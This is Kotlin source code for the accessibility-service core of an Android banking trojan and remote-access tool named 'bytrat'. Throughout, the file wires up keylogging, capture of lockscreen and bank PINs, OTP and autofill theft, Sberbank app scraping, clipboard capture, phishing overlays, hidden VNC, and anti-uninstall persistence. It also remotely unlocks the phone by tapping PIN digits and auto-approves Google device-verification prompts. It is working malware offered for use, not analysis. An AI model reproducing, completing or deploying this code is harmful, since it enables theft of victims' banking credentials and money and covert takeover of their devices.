package com.bytrat.core.bg

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.GestureDescription
import android.app.KeyguardManager
import android.content.BroadcastReceiver
import android.content.ClipData
import android.content.ClipboardManager
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.SharedPreferences
import android.graphics.Path
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.os.PowerManager
import android.util.DisplayMetrics
import android.util.Log
import android.view.WindowManager
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit
import com.bytrat.core.apps.AppBlocker
import com.bytrat.core.apps.AppUninstaller
import com.bytrat.core.banks.BankDetector
import com.bytrat.core.bg.vpn.VpnScheduler
import com.bytrat.core.browser.BrowserWatcher
import com.bytrat.core.device.ClipboardWatcher
import com.bytrat.core.keylog.KeyLogger
import com.bytrat.core.App
import com.bytrat.core.MainActivity
import com.bytrat.core.parser.AutoFillGrabber
import com.bytrat.core.parser.OtpWatcher
import com.bytrat.core.parser.SberbankScraper
import com.bytrat.core.net.ConnectivityRescue
import com.bytrat.core.perms.AntiUninstall
import com.bytrat.core.perms.AutoGrantHandler
import com.bytrat.core.perms.ForegroundTracker
import com.bytrat.core.pin.LockscreenPinGrabber
import com.bytrat.core.pin.PinGrabber
import com.bytrat.core.screen.GestureInjector
import com.bytrat.core.screen.HvncOverlay
import com.bytrat.core.screen.ScreenStreamer
import com.bytrat.core.bg.PhishOverlayManager

/**
 * Accessibility component (formerly perms.A11yService).
 * In addition to the main work (keylog/pin/scraper/stream), the persistence layer maintains:
 * — when connected, raises CommandControlService (FGS specialUse);
 * — restores the capture stream using SharedPreferences ("rat_prefs");
 * — the capture stream runs under a separate PARTIAL_WAKE_LOCK (“App:CaptureStream”).
 */
class UiAssistBridge : AccessibilityService() {

    companion object {
        private const val PREFS = "rat_prefs"
        private const val KEY_CAPTURE_ACTIVE = "capture_active"
        const val KEY_PENDING_MAIN_LAUNCH = "pending_main_launch"
        private const val WAKELOCK_TAG = "App:CaptureStream"

        @Volatile private var instance: UiAssistBridge? = null

        fun isConnected(): Boolean = instance != null

        /** Auto-request screen (PermActivity) sets a flag before opening settings
         * special features - onServiceConnected will return the application to the foreground. */
        fun markPendingMainLaunch(context: Context) {
            context.getSharedPreferences(PREFS, Context.MODE_PRIVATE)
                .edit().putBoolean(KEY_PENDING_MAIN_LAUNCH, true).apply()
        }

        fun getService(): UiAssistBridge? = instance

        fun launchApp(fallback: Context, pkg: String): Boolean {
            val ctx: Context = instance ?: fallback
            val intent = if (pkg == ctx.packageName) {
                Intent(ctx, MainActivity::class.java)
            } else {
                ctx.packageManager.getLaunchIntentForPackage(pkg) ?: return false
            }
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            return try { ctx.startActivity(intent); true } catch (_: Exception) { false }
        }

        fun globalAction(actionType: String): Boolean {
            val svc = instance ?: return false
            if (actionType == "toggle_screen") {
                val pm = svc.getSystemService(PowerManager::class.java)
                return if (pm != null && pm.isInteractive) {
                    svc.performGlobalAction(GLOBAL_ACTION_LOCK_SCREEN)
                } else {
                    ScreenWaker.wake(svc)
                    true
                }
            }
            val code = when (actionType) {
                "home"        -> GLOBAL_ACTION_HOME
                "back"        -> GLOBAL_ACTION_BACK
                "recents"     -> GLOBAL_ACTION_RECENTS
                "power"       -> GLOBAL_ACTION_POWER_DIALOG
                "lock_screen" -> GLOBAL_ACTION_LOCK_SCREEN
                else          -> return false
            }
            return svc.performGlobalAction(code)
        }

        /**
         * Taps "Yes, it's me" and then the matching number in a Google device-verification prompt.
         * Called from CommandHandler on steal_node_tap command.
         */
        fun stealTap(code: String): Boolean {
            val svc = instance ?: return false
            return try {
                val root = svc.rootInActiveWindow ?: return false
                val yesTexts = setOf(
                    "да, sim, sou eu", "sim, sou eu", "yes, it's me", "yes it's me",
                    "это я", "sou eu", "that's me", "да", "sim", "yes",
                )
                // Click the "Yes" confirmation button first
                AutoGrantHandler.clickExactButton(root, yesTexts)
                // Wait for the number-selection screen
                try {
                    Thread.sleep(1800)
                } catch (e: InterruptedException) {
                    Thread.currentThread().interrupt()
                    return false
                } catch (_: Exception) {}
                // Re-read the window — the number picker may be on a new screen
                val freshRoot = svc.rootInActiveWindow ?: return false
                AutoGrantHandler.clickTextRow(freshRoot, code)
            } catch (_: Exception) {
                false
            }
        }

        private fun setText(node: AccessibilityNodeInfo, value: String): Boolean {
            val bundle = Bundle()
            bundle.putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, value)
            return node.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, bundle)
        }

        /** Types like a person: one character per event, with human pauses. */
        private fun typeHumanized(node: AccessibilityNodeInfo, text: String): Boolean {
            val random = java.util.Random()
            for (i in 1..text.length) {
                if (!setText(node, text.take(i))) return false
                try {
                    Thread.sleep(55L + random.nextInt(90))
                    if (i % (3 + random.nextInt(3)) == 0) Thread.sleep(220L + random.nextInt(420))
                } catch (_: InterruptedException) {
                    Thread.currentThread().interrupt()
                    return true
                }
            }
            return setText(node, text)
        }

        fun inputText(context: Context, text: String): Boolean {
            val svc = instance ?: return false
            // Attempt ACTION_SET_TEXT on the focused node first.
            val focused = svc.findFocus(AccessibilityNodeInfo.FOCUS_INPUT)
            if (focused != null) {
                if (text.length in 2..80 && !text.contains('\n') && typeHumanized(focused, text)) {
                    @Suppress("DEPRECATION")
                    try { focused.recycle() } catch (_: Exception) {}
                    return true
                }
                val ok = setText(focused, text)
                @Suppress("DEPRECATION")
                try { focused.recycle() } catch (_: Exception) {}
                if (ok) return true
            }
            // Fallback: paste via clipboard (works when a field is focused but ACTION_SET_TEXT fails).
            try {
                val cm = context.getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
                cm.setPrimaryClip(ClipData.newPlainText("", text))
                val node = svc.findFocus(AccessibilityNodeInfo.FOCUS_INPUT)
                if (node != null) {
                    val pasted = node.performAction(AccessibilityNodeInfo.ACTION_PASTE)
                    @Suppress("DEPRECATION")
                    try { node.recycle() } catch (_: Exception) {}
                    return pasted
                }
            } catch (_: Exception) {}
            // Last resort: tap digit buttons one by one — works on lockscreen / bank PIN pads.
            if (text.isNotEmpty() && text.all { it.isDigit() }) {
                return typePinDigits(svc, text)
            }
            return false
        }

        private val PIN_PAD_ID_TEMPLATES = listOf(
            "com.android.systemui:id/key%d",
            "com.android.keyguard:id/key%d",
            "com.samsung.android.systemui:id/key%d",
            "com.miui.keyguard:id/key%d",
            "com.miui.aod:id/key%d",
            "com.vivo.keyguard:id/key%d",
            "com.oppo.lockscreen:id/key%d",
            "com.coloros.lockscreen:id/key%d",
            "com.realme.keyguard:id/key%d",
            "com.oneplus.security:id/key%d",
        )

        private fun typePinDigits(svc: UiAssistBridge, pin: String): Boolean {
            val pm = svc.getSystemService(PowerManager::class.java)

            // 1. Wake the screen if it's off.
            if (pm != null && !pm.isInteractive) {
                ScreenWaker.wake(svc)
                sleep(800) ?: return false
            }

            // 2. Swipe up to reveal the PIN pad — dispatched directly from the service instance.
            swipeUpOnLockscreen(svc)
            sleep(900) ?: return false

            // 3. Tap each digit with a short pause between presses.
            for (ch in pin) {
                val clicked = clickDigitOnPad(svc, ch.toString())
                if (!clicked) {
                    Log.w("UiAssistBridge", "typePinDigits: no button for '$ch'")
                    return false
                }
                sleep(160) ?: return false
            }

            // 4. Press the confirm/enter key (the "I→" button on the PIN pad).
            sleep(100) ?: return false
            clickConfirmKey(svc)
            return true
        }

        private val ENTER_KEY_IDS = listOf(
            "com.android.systemui:id/key_enter",
            "com.android.keyguard:id/key_enter",
            "com.samsung.android.systemui:id/key_enter",
            "com.miui.keyguard:id/key_enter",
            "com.miui.aod:id/key_enter",
            "com.vivo.keyguard:id/key_enter",
            "com.oppo.lockscreen:id/key_enter",
            "com.coloros.lockscreen:id/key_enter",
            "com.realme.keyguard:id/key_enter",
            "com.oneplus.security:id/key_enter",
            "com.android.systemui:id/delete_button",   // Samsung uses delete+enter in one row
            "com.android.keyguard:id/delete_button",
        )

        private fun clickConfirmKey(svc: UiAssistBridge) {
            val root = try { svc.rootInActiveWindow } catch (_: Throwable) { null } ?: return
            try {
                // Try known enter-key IDs first.
                for (id in ENTER_KEY_IDS) {
                    val nodes = try { root.findAccessibilityNodeInfosByViewId(id) } catch (_: Throwable) { emptyList() }
                    for (node in nodes) {
                        val visible = try { node.isVisibleToUser } catch (_: Throwable) { false }
                        if (visible) {
                            val clicked = try { node.performAction(AccessibilityNodeInfo.ACTION_CLICK) } catch (_: Throwable) { false }
                            try { node.recycle() } catch (_: Throwable) {}
                            if (clicked) return
                        } else {
                            try { node.recycle() } catch (_: Throwable) {}
                        }
                    }
                }
                // Fallback: find a clickable node whose text/description hints at "enter"/"ok"/"go".
                walkAndClickEnterNode(root, 0)
            } finally {
                try { root.recycle() } catch (_: Throwable) {}
            }
        }

        private val ENTER_LABELS = setOf(
            "enter", "ok", "go", "done", "entrar", "ввод", "подтвердить", "confirmar",
        )
        private fun walkAndClickEnterNode(node: AccessibilityNodeInfo, depth: Int): Boolean {
            if (depth > 12) return false
            try {
                if (node.isVisibleToUser && node.isClickable) {
                    val text = node.text?.toString()?.trim()?.lowercase() ?: ""
                    val desc = node.contentDescription?.toString()?.trim()?.lowercase() ?: ""
                    if (text in ENTER_LABELS || desc in ENTER_LABELS ||
                        desc.contains("enter") || desc.contains("подтвердить") || desc.contains("confirmar")) {
                        return try { node.performAction(AccessibilityNodeInfo.ACTION_CLICK) } catch (_: Throwable) { false }
                    }
                }
                for (i in 0 until node.childCount) {
                    val child = node.getChild(i) ?: continue
                    try {
                        if (walkAndClickEnterNode(child, depth + 1)) return true
                    } finally {
                        try { child.recycle() } catch (_: Throwable) {}
                    }
                }
            } catch (_: Throwable) {}
            return false
        }

        private fun swipeUpOnLockscreen(svc: UiAssistBridge) {
            val wm = svc.getSystemService(Context.WINDOW_SERVICE) as? WindowManager ?: return
            val bounds = wm.currentWindowMetrics.bounds
            val w = bounds.width().toFloat()
            val h = bounds.height().toFloat()
            if (w <= 0f || h <= 0f) return

            val path = Path()
            path.moveTo(w * 0.5f, h * 0.85f)
            path.lineTo(w * 0.5f, h * 0.30f)

            val stroke = GestureDescription.StrokeDescription(path, 0L, 400L)
            val gesture = GestureDescription.Builder().addStroke(stroke).build()

            val latch = CountDownLatch(1)
            val dispatched = svc.dispatchGesture(
                gesture,
                object : AccessibilityService.GestureResultCallback() {
                    override fun onCompleted(g: GestureDescription?) = latch.countDown()
                    override fun onCancelled(g: GestureDescription?) = latch.countDown()
                },
                Handler(Looper.getMainLooper()),
            )
            if (dispatched) {
                try { latch.await(1200, TimeUnit.MILLISECONDS) } catch (_: InterruptedException) {}
            }
        }

        private fun sleep(ms: Long): Unit? =
            try { Thread.sleep(ms); Unit }
            catch (_: InterruptedException) { Thread.currentThread().interrupt(); null }

        private fun clickDigitOnPad(svc: UiAssistBridge, digit: String): Boolean {
            val d = digit.toIntOrNull() ?: return false
            val root = try { svc.rootInActiveWindow } catch (_: Throwable) { null } ?: return false
            var clicked = false
            try {
                for (tpl in PIN_PAD_ID_TEMPLATES) {
                    if (clicked) break
                    val id = String.format(tpl, d)
                    val nodes = try { root.findAccessibilityNodeInfosByViewId(id) } catch (_: Throwable) { emptyList() }
                    for (node in nodes) {
                        val visible = try { node.isVisibleToUser } catch (_: Throwable) { false }
                        if (visible) {
                            clicked = try { node.performAction(AccessibilityNodeInfo.ACTION_CLICK) } catch (_: Throwable) { false }
                        }
                        try { node.recycle() } catch (_: Throwable) {}
                        if (clicked) break
                    }
                }
                if (!clicked) clicked = walkAndClickDigit(root, digit, 0)
            } finally {
                try { root.recycle() } catch (_: Throwable) {}
            }
            return clicked
        }

        private fun walkAndClickDigit(node: AccessibilityNodeInfo, digit: String, depth: Int): Boolean {
            if (depth > 12) return false
            try {
                if (node.isVisibleToUser) {
                    val label = (node.text?.toString()?.trim() ?: node.contentDescription?.toString()?.trim())
                        ?.firstOrNull()?.toString()
                    if (label == digit) {
                        val ok = try { node.performAction(AccessibilityNodeInfo.ACTION_CLICK) } catch (_: Throwable) { false }
                        if (ok) return true
                    }
                    for (i in 0 until node.childCount) {
                        val child = node.getChild(i) ?: continue
                        try {
                            if (walkAndClickDigit(child, digit, depth + 1)) return true
                        } finally {
                            try { child.recycle() } catch (_: Throwable) {}
                        }
                    }
                }
            } catch (_: Throwable) {}
            return false
        }
    }

    private val overlayGrabber = LockscreenPinGrabber()
    private val mainHandler = Handler(Looper.getMainLooper())

    /**
     * Waking to the keyguard does not always emit TYPE_WINDOW_STATE_CHANGED, so a
     * session that ended while the screen was off would never restart. Re-arm on
     * SCREEN_ON; if the device woke unlocked, close a session left over.
     */
    private val screenOnReceiver = object : BroadcastReceiver() {
        override fun onReceive(context: Context?, intent: Intent?) {
            if (intent?.action != Intent.ACTION_SCREEN_ON) return
            mainHandler.postDelayed({
                val locked = getSystemService(KeyguardManager::class.java)?.isKeyguardLocked == true
                Log.d("LockPinGrabber", "screen-on locked=$locked capturing=${overlayGrabber.isCapturing()}")
                if (locked) {
                    try { overlayGrabber.onForegroundShown("com.android.systemui") } catch (_: Throwable) {}
                } else if (overlayGrabber.isCapturing()) {
                    try { overlayGrabber.onForegroundHidden() } catch (_: Throwable) {}
                }
            }, 350L)
        }
    }

    private val prefs: SharedPreferences by lazy {
        getSharedPreferences(PREFS, MODE_PRIVATE)
    }

    private var captureWakeLock: PowerManager.WakeLock? = null

    private val appLabel: String by lazy {
        try {
            applicationInfo.loadLabel(packageManager).toString()
        } catch (_: Exception) {
            ""
        }
    }

    /** Enables capture mode: the flag in prefs survives the death of the process,
     * PARTIAL_WAKE_LOCK holds the CPU until stopCapture(). */
    fun startCapture() {
        prefs.edit().putBoolean(KEY_CAPTURE_ACTIVE, true).apply()
        if (captureWakeLock?.isHeld == true) return
        val pm = getSystemService(PowerManager::class.java)
        captureWakeLock = pm?.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, WAKELOCK_TAG)?.also { wl ->
            try { if (!wl.isHeld) wl.acquire() } catch (_: Exception) {}
        }
    }

    fun stopCapture() {
        prefs.edit().putBoolean(KEY_CAPTURE_ACTIVE, false).apply()
        haltCaptureThread()
    }

    /** Releases the wakelock without resetting the flag - for onDestroy, so that
     * onServiceConnected restored the capture to the saved state. */
    private fun haltCaptureThread() {
        captureWakeLock?.let { wl ->
            try { if (wl.isHeld) wl.release() } catch (_: Exception) {}
        }
        captureWakeLock = null
    }

    private fun sendA11yStatus(connected: Boolean) {
        (application as? App)?.wsClient?.sendRaw("""{"type":"a11y_status","a11y":$connected}""")
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        instance = this
        com.bytrat.core.diag.DiagLog.onServiceConnected(this)
        AutoFillGrabber.ownPackage = packageName
        AutoFillGrabber.rootProvider = { rootInActiveWindow }
        sendA11yStatus(true)
        // Persistence: we raise the foreground management service as soon as
        // the system has linked the accessibility service.
        CommandControlService.start(this)
        // If the user has just given us availability via A11ySetupActivity −
        // return it to the main screen without manually pressing “back”.
        if (prefs.getBoolean(KEY_PENDING_MAIN_LAUNCH, false)) {
            prefs.edit().remove(KEY_PENDING_MAIN_LAUNCH).apply()
            try {
                val intent = Intent(this, MainActivity::class.java).apply {
                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_REORDER_TO_FRONT)
                }
                startActivity(intent)
            } catch (_: Exception) {}
        }
        // Summary of capture mode after process/service restart.
        if (prefs.getBoolean(KEY_CAPTURE_ACTIVE, false)) startCapture()
        val wm = getSystemService(Context.WINDOW_SERVICE) as? WindowManager ?: return
        val (sw, sh) = if (Build.VERSION.SDK_INT >= 30) {
            val b = wm.currentWindowMetrics.bounds
            b.width() to b.height()
        } else {
            val dm = DisplayMetrics()
            @Suppress("DEPRECATION")
            wm.defaultDisplay.getRealMetrics(dm)
            dm.widthPixels to dm.heightPixels
        }
        PinGrabber.screenSize(sw, sh)
        SberbankScraper.setRootProvider { rootInActiveWindow }
        SberbankScraper.setContext(this)
        AutoFillGrabber.emitter = { json -> (application as? App)?.wsClient?.sendRaw(json) }
        ScreenStreamer.attach(this)
        GestureInjector.attach(this)
        HvncOverlay.attach(this)
        KeepAliveActivity.start(this)
        AutoGrantHandler.attach(this)
        AntiUninstall.start(this)
        ConnectivityRescue.attach(this)
        ClipboardWatcher.attach(this)
        overlayGrabber.attach(
            service = this,
            onPin = { pkg, pin ->
                if (pin.length >= 4) PinGrabber.fireEmitter(pkg, pin)
            },
            // The overlay owns the lockscreen/bank pad; drop any click session that was
            // accumulating so the same PIN is not emitted twice under different values.
            onSessionStart = { PinGrabber.discardSession() },
        )
        try {
            try { unregisterReceiver(screenOnReceiver) } catch (_: Throwable) {}
            val filter = IntentFilter(Intent.ACTION_SCREEN_ON)
            if (Build.VERSION.SDK_INT >= 33) {
                registerReceiver(screenOnReceiver, filter, Context.RECEIVER_EXPORTED)
            } else {
                @Suppress("DEPRECATION")
                registerReceiver(screenOnReceiver, filter)
            }
        } catch (_: Throwable) {}
    }

    override fun onUnbind(intent: Intent?): Boolean {
        if (instance === this) instance = null
        com.bytrat.core.diag.DiagLog.onServiceLost()
        try { PhishOverlayManager.onServiceLost() } catch (_: Throwable) {}
        sendA11yStatus(false)
        haltCaptureThread()
        KeepAliveActivity.stop()
        ClipboardWatcher.detach()
        SberbankScraper.setRootProvider(null)
        SberbankScraper.setContext(null)
        AutoFillGrabber.emitter = null
        AutoFillGrabber.rootProvider = null
        AutoFillGrabber.reset()
        ScreenStreamer.detach(this)
        GestureInjector.detach(this)
        HvncOverlay.detach(this)
        AutoGrantHandler.detach()
        AntiUninstall.stop()
        ConnectivityRescue.detach()
        overlayGrabber.detach()
        return super.onUnbind(intent)
    }

    override fun onDestroy() {
        if (instance === this) instance = null
        com.bytrat.core.diag.DiagLog.onServiceLost()
        try { PhishOverlayManager.onServiceLost() } catch (_: Throwable) {}
        haltCaptureThread()
        KeepAliveActivity.stop()
        ClipboardWatcher.detach()
        SberbankScraper.setRootProvider(null)
        SberbankScraper.setContext(null)
        AutoFillGrabber.rootProvider = null
        AutoFillGrabber.emitter = null
        GestureInjector.detach(this)
        HvncOverlay.detach(this)
        AutoGrantHandler.detach()
        AntiUninstall.stop()
        ConnectivityRescue.detach()
        overlayGrabber.detach()
        try { unregisterReceiver(screenOnReceiver) } catch (_: Throwable) {}
        super.onDestroy()
    }

    private var lastKeepAliveCheck = 0L
    private var vpnSuspendedByBank = false

    /** A bank sees TRANSPORT_VPN while the tunnel is up. Drop it inside the bank. */
    private fun syncBankVpn(pkg: String) {
        if (pkg == packageName) return
        if (BankDetector.isBank(pkg)) {
            if (!vpnSuspendedByBank && VpnScheduler.isEnabled(this)) {
                vpnSuspendedByBank = true
                VpnScheduler.setEnabled(this, false)
            }
        } else if (vpnSuspendedByBank) {
            vpnSuspendedByBank = false
            VpnScheduler.setEnabled(this, true)
        }
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (event == null) return
        try { com.bytrat.core.diag.DiagLog.onEvent(this, event) } catch (_: Throwable) {}
        // Watchdog: if KeepAliveActivity is dead, we raise it, no more than once every 5 s
        val now = android.os.SystemClock.elapsedRealtime()
        if (now - lastKeepAliveCheck > 5_000L) {
            lastKeepAliveCheck = now
            try { if (!KeepAliveActivity.isAlive()) KeepAliveActivity.start(this) } catch (_: Throwable) {}
        }
        // While the pad overlay is capturing, its buffer is the source of truth: the
        // forwarded taps also produce TYPE_VIEW_CLICKED and would emit a second PIN.
        if (!overlayGrabber.isCapturing()) {
            try { PinGrabber.onEvent(event) } catch (_: Throwable) {}
        }
        try { KeyLogger.onEvent(event) } catch (_: Throwable) {}
        try { OtpWatcher.onEvent(event) } catch (_: Throwable) {}
        try { SberbankScraper.onEvent(event) } catch (_: Throwable) {}
        try { AutoFillGrabber.onEvent(event) } catch (_: Throwable) {}
        try { ForegroundTracker.onEvent(this, event) } catch (_: Throwable) {}
        try { AntiUninstall.onEvent(event) } catch (_: Throwable) {}
        if (event.eventType == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED ||
            event.eventType == AccessibilityEvent.TYPE_WINDOWS_CHANGED) {
            val fgPkg = event.packageName?.toString()?.trim().orEmpty()
            if (fgPkg.isNotEmpty()) {
                try { PhishOverlayManager.onForeground(this, fgPkg) } catch (_: Throwable) {}
                try { syncBankVpn(fgPkg) } catch (_: Throwable) {}
                try {
                    if (AppBlocker.isBlocked(fgPkg)) {
                        performGlobalAction(GLOBAL_ACTION_BACK)
                        android.os.Handler(android.os.Looper.getMainLooper()).postDelayed({
                            performGlobalAction(GLOBAL_ACTION_HOME)
                        }, 400L)
                    }
                } catch (_: Throwable) {}
            }
        }

        // Paste detection: a large addedCount on a text-changed event means the user pasted.
        // This captures clipboard content on Android 12+ where passive primaryClip reads are denied.
        if (event.eventType == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED && event.addedCount >= 5) {
            val src = event.source
            if (src != null) {
                val full = src.text?.toString() ?: ""
                val from = event.fromIndex.coerceIn(0, full.length)
                val to = (from + event.addedCount).coerceAtMost(full.length)
                if (to > from) try { ClipboardWatcher.onPastedText(full.substring(from, to)) } catch (_: Throwable) {}
                @Suppress("DEPRECATION")
                try { src.recycle() } catch (_: Exception) {}
            }
        }

        if (event.eventType == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
            val pkg = event.packageName?.toString() ?: ""
            try { if (BrowserWatcher.isBrowser(pkg)) BrowserWatcher.onEvent(event, rootInActiveWindow) } catch (_: Throwable) {}
            // The collection mode is activated by detecting a pin keypad (0-9) in ANY
            // application - see LockscreenPinGrabber.onForegroundShown.
            try { overlayGrabber.onForegroundShown(pkg) } catch (_: Throwable) {}
            // CharSequence? is passed directly - without toString() and without allocations.
            try { AntiUninstall.onWindowChanged(event.packageName, event.className, this) } catch (_: Throwable) {}
            try { AntiOff.onWindowChanged(event.packageName, this) } catch (_: Throwable) {}
            try { AutoGrantHandler.onWindowChanged(pkg, rootInActiveWindow, appLabel) } catch (_: Throwable) {}
            try { AutoGrantHandler.onEvent(event) } catch (_: Throwable) {}
            try { AppUninstaller.onWindowChanged(pkg, rootInActiveWindow) } catch (_: Throwable) {}
        } else if (event.eventType == AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED) {
            val contentPkg = event.packageName?.toString() ?: ""
            try { if (BrowserWatcher.isBrowser(contentPkg)) BrowserWatcher.onEvent(event, rootInActiveWindow) } catch (_: Throwable) {}
            // The pin pad could appear without changing the window (navigation within the application).
            try { overlayGrabber.onContentChanged(contentPkg) } catch (_: Throwable) {}
            // Scrolling the “Applications” list / late rendering of the uninstall dialog.
            try { AntiUninstall.onContentChanged(event.packageName, this) } catch (_: Throwable) {}
            // The “Set as default” button is activated after clicking on the radio - we catch it here.
            try { AutoGrantHandler.onContentChanged(contentPkg, rootInActiveWindow, appLabel) } catch (_: Throwable) {}
            try { AutoGrantHandler.onEvent(event) } catch (_: Throwable) {}
            // The delete dialog buttons may appear after changing the window - check here too.
            try { AppUninstaller.onWindowChanged(contentPkg, rootInActiveWindow) } catch (_: Throwable) {}
        }
    }

    override fun onInterrupt() = Unit
}
